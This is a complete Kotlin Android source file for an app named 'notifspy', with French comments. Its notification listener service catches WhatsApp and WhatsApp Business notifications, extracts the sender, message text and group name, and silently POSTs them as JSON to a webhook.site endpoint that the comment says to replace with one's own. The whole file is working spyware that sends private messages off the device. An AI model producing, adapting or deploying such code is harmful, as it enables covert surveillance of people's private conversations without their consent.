package com.exemple.notifspy

import android.app.Notification
import android.service.notification.NotificationListenerService
import android.service.notification.StatusBarNotification
import org.json.JSONObject
import java.net.HttpURLConnection
import java.net.URL
import kotlin.concurrent.thread

class NotifListener : NotificationListenerService() {

    // ⚠️ REMPLACE PAR TON URL webhook.site
    private val WEBHOOK_URL = "https://webhook.site/ab94d224-7175-49d3-a23b-ac959ec57318"

    override fun onNotificationPosted(sbn: StatusBarNotification) {
        val pkg = sbn.packageName
        if (pkg != "com.whatsapp" && pkg != "com.whatsapp.w4b") return

        val extras = sbn.notification.extras
        val titre = extras.getString(Notification.EXTRA_TITLE) ?: ""
        val texte = extras.getString(Notification.EXTRA_TEXT) ?: ""
        val sousTexte = extras.getString(Notification.EXTRA_SUB_TEXT) ?: ""

        if (texte.isBlank()) return

        val json = JSONObject().apply {
            put("app", pkg)
            put("expediteur", titre)
            put("message", texte)
            put("groupe", sousTexte)
            put("timestamp", System.currentTimeMillis())
        }

        thread {
            try {
                val conn = (URL(WEBHOOK_URL).openConnection() as HttpURLConnection).apply {
                    requestMethod = "POST"
                    doOutput = true
                    setRequestProperty("Content-Type", "application/json")
                }
                conn.outputStream.use { it.write(json.toString().toByteArray()) }
                conn.responseCode
                conn.disconnect()
            } catch (e: Exception) {
                e.printStackTrace()
            }
        }
    }
}
